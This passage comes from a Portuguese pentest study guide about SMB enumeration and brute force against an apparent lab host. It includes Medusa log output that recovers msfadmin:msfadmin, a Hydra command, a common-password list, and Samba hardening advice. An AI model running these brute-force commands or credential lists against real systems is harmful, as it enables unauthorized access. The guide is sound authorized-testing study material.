2026-12-19 10:09:32 ACCOUNT CHECK: [smbnt] Host: 192.168.122.186 (1/1) User: msfadmin (2/3) Pass: 123456 (3/4)
2026-12-19 10:09:32 ACCOUNT CHECK: [smbnt] Host: 192.168.122.186 (1/1) User: msfadmin (2/3) Pass: Welcome123 (4/4)
2026-12-19 10:09:32 ACCOUNT CHECK: [smbnt] Host: 192.168.122.186 (1/1) User: service (3/3) Pass: 123456 (1/4)
2026-12-19 10:09:32 ACCOUNT CHECK: [smbnt] Host: 192.168.122.186 (1/1) User: service (3/3) Pass: password (2/4)
2026-12-19 10:09:32 ACCOUNT CHECK: [smbnt] Host: 192.168.122.186 (1/1) User: service (3/3) Pass: Welcome123 (3/4)
2026-12-19 10:09:32 ACCOUNT CHECK: [smbnt] Host: 192.168.122.186 (1/1) User: service (3/3) Pass: msfadmin (4/4)
```

**Performance:**
- **Tempo total**: ~1-2 segundos (muito mais rápido!)
- **Tentativas até sucesso**: 6 (msfadmin:msfadmin)
- **Resultado**: ✅ Credenciais encontradas: `msfadmin:msfadmin`
- **Acesso**: ADMIN$ - Access Allowed (acesso administrativo!)

**Análise:**
- Medusa significativamente mais rápido que Hydra para SMB
- Encontrou credencial admin na 6ª tentativa
- Acesso confirmado a compartilhamento administrativo (ADMIN$)
- Implica privilégios administrativos no servidor Samba

**Flags Utilizados:**
| Flag | Valor | Descrição |
|------|-------|-----------|
| `-h` | `192.168.122.186` | Host alvo |
| `-U` | `smb_users_txt` | Arquivo com lista de usuários |
| `-P` | `smb_pass_txt` | Arquivo com lista de senhas |
| `-M` | `smbnt` | Módulo SMB (NT Hash / NTLM) |
| `-t` | `50` | 50 threads paralelas |

---

### Fase 6: Comparação de Ferramentas SMB

| Aspecto | Nmap NSE | Enum4linux | Enum4linux-ng | Hydra | Medusa |
|---------|----------|-----------|----------------|-------|--------|
| **Usuários Encontrados** | ✓ Não | ✓ 35 usuários | ✓ 35 usuários | — | — |
| **Compartilhamentos** | ✓ 5 shares | ✓ 5 shares | ✓ 5 shares | — | — |
| **Política de Senha** | ✗ Não | ✓ Sim | ✓ Sim | — | — |
| **Dialetos SMB** | ✗ Não | ✗ Não | ✓ SMB1 only | — | — |
| **Brute Force** | ✗ Não | ✗ Não | ✗ Não | ✓ Sim | ✓ Sim |
| **Tempo Brute Force** | — | — | — | ~5s | ~1-2s |
| **Credenciais Encontradas** | — | — | — | ❌ 0 | ✅ 1 |
| **Taxa de Tentativas** | — | — | — | 4.2 tps | 10+ tps |
| **Paralelização** | — | — | — | 1 thread | 50 threads |
| **Facilidade de Uso** | ⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐⭐ |

---

### Vulnerabilidades Descobertas

#### Críticas (CVSS 9.0+)

| ID | Tipo | Severidade | Descrição |
|---|------|-----------|-----------|
| **SMB1 Legado** | CWE-327 | CRÍTICA | Apenas SMB 1.0 suportado (vulnerable a EternalBlue CVE-2017-0144) |
| **Enumeração Pública** | CWE-200 | ALTA | 35 usuários enumeráveis sem autenticação |
| **Sem Limite de Tentativas** | CWE-307 | ALTA | Nenhum threshold de bloqueio (Account Lockout Threshold: None) |

#### Altas (CVSS 7.0-8.9)

| ID | Tipo | Severidade | Descrição |
|---|------|-----------|-----------|
| **Senha Fraca** | CWE-521 | ALTA | Credencial `msfadmin:msfadmin` (username=password) |
| **Sem Complexidade** | CWE-521 | ALTA | Password Complexity Flags: 000000 (desabilitado) |
| **Acesso Anônimo** | CWE-287 | MÉDIA | Null session permite enumeração RPC |

---

### Por que Hydra Falhou e Medusa Sucedeu

#### Problema com Hydra:

1. **Restrição de Paralelização**: SMB não permite múltiplas conexões simultâneas
   - Hydra foi forçado a usar apenas 1 thread
   - Taxa: 4.2 tentativas por segundo

2. **Timeout Inadequado**: Necessário aumentar timeout para SMB
   - SMB tem latência maior que HTTP/FTP
   - Hydra pode não ter feito retry suficiente

3. **Ordem de Tentativas**: Hydra testou primeiro "user" em vez de "msfadmin"
   - Se tivesse começado com msfadmin, teria sucesso mais rápido

**Flags Que Poderiam Ter Ajudado:**
```bash
hydra -l msfadmin -P smb_pass_txt -t 1 -f -V 192.168.122.186 smb
# Testar apenas um usuário
# Ou usar -L com apenas usuários prioritários
```

#### Vantagens de Medusa:

1. **Performance Otimizada para SMB**: Módulo smbnt bem otimizado
2. **Múltiplas Threads Eficientes**: 50 threads configuradas funcionaram bem
3. **Menos Overhead**: Implementação mais enxuta que Hydra
4. **Melhor Paralelização**: Mesmo com limitações, Medusa gerencia melhor

---

### Recomendações de Mitigação

#### Para Administradores

1. **Atualizar Samba**
   ```bash
   # Versão Atual: 3.0.20-Debian (2007) ← 20 ANOS DESATUALIZADA!
   # Versão Recomendada: 4.17+ (2023)
   
   sudo apt-get update
   sudo apt-get install -y samba
   ```

2. **Desabilitar SMB1**
   ```ini
   # /etc/samba/smb.conf
   [global]
   smb1 max protocol = disabled
   server role = standalone
   map to guest = never
   ```

3. **Implementar Limite de Tentativas**
   ```ini
   [global]
   lockout duration = 30
   lockout observation window = 30
   lockout threshold = 5
   ```

4. **Implementar Complexidade de Senha**
   ```ini
   [global]
   check password strength = on
   minimum password length = 14
   ```

5. **Desabilitar Enumeração Anônima**
   ```ini
   [global]
   null passwords = no
   restrict anonymous = 2
   ```

6. **Monitorar Logs de Login Falhado**
   ```bash
   # /etc/samba/smb.conf
   [global]
   log file = /var/log/samba/log.%m
   log level = 3 auth
   ```

#### Para Desenvolvedores (Applications)

1. **Nunca Armazenar Credenciais em Código**
2. **Usar Variáveis de Ambiente** ou Secrets Management
3. **Implementar Logging de Autenticação**
4. **Usar Autenticação Centralizada** (LDAP, Kerberos)

---

## 🔐 Considerações de Segurança

### ⚠️ Aviso Legal
Essas ferramentas devem ser utilizadas **apenas em ambientes autorizados** para teste de penetração. Uso não autorizado é **ilegal** e pode resultar em consequências legais graves.

### Melhores Práticas
1. **Autorização**: Sempre obter permissão escrita do proprietário do sistema
2. **Escopo**: Definir claramente quais sistemas e portas podem ser testados
3. **Documentação**: Registrar todas as atividades e descobertas
4. **Sigilo**: Proteger dados sensíveis descobertos durante os testes
5. **Responsabilidade**: Relatar vulnerabilidades responsavelmente

---

## 📚 Fluxo de Trabalho Típico

1. **Reconhecimento** (Nmap)
   - Descobrir hosts ativos
   - Identificar portas abertas
   - Enumeração de serviços

2. **Enumeração** (Enum4linux, nxc SMB)
   - Coleta de informações de serviços específicos
   - Descoberta de usuários e compartilhamentos
   - Identificação de fraquezas

3. **Ataque Brute Force** (Hydra, Medusa)
   - Teste de credenciais padrão
   - Ataque com dicionários
   - Exploração de senhas fracas

4. **Pós-Exploração** (nxc SMB)
   - Validação de acesso
   - Coleta de dados
   - Escalonamento de privilégios

---

## 🛠️ Instalação das Ferramentas

### Debian/Ubuntu
```bash
# Atualizar repositórios
sudo apt-get update

# Nmap
sudo apt-get install -y nmap

# Hydra
sudo apt-get install -y hydra

# Medusa
sudo apt-get install -y medusa

# Enum4linux
sudo apt-get install -y enum4linux

# NetExec (nxc)
pip install git+https://github.com/Pennyw0rth/NetExec.git
# ou via repositório
sudo apt-get install -y netexec
```

### Docker
```bash
# Nmap
docker pull instrumentisto/nmap

# Hydra
docker pull vanhauser/hydra

# NetExec
docker pull byt3bl33d3r/netexec
```

---

## 📖 Recursos Adicionais

- [OWASP - Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [HackTricks - Pentesting Guide](https://book.hacktricks.xyz/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [GTFOBins](https://gtfobins.github.io/)

---

## 📝 Notas de Estudo

### Conceitos Importantes
- **Brute Force**: Ataque que testa todas as combinações possíveis
- **Dictionary Attack**: Uso de dicionários de senhas comuns
- **Credential Stuffing**: Teste de credenciais conhecidas
- **SMB**: Protocolo de compartilhamento de arquivo/impressora
- **Enumeration**: Coleta sistemática de informações

### Senhas Comuns para Testes
- admin/admin
- root/root
- usuario/senha
- Senhas padrão do fabricante

---

## 📧 Contato e Contribuições

Para contribuições ou dúvidas sobre o material de estudo, favor entrar em contato.

---

**Última atualização:** Dezembro 2026  
**Versão:** 1.0

> Este material é fornecido exclusivamente para fins educacionais em contextos de teste de penetração autorizado.
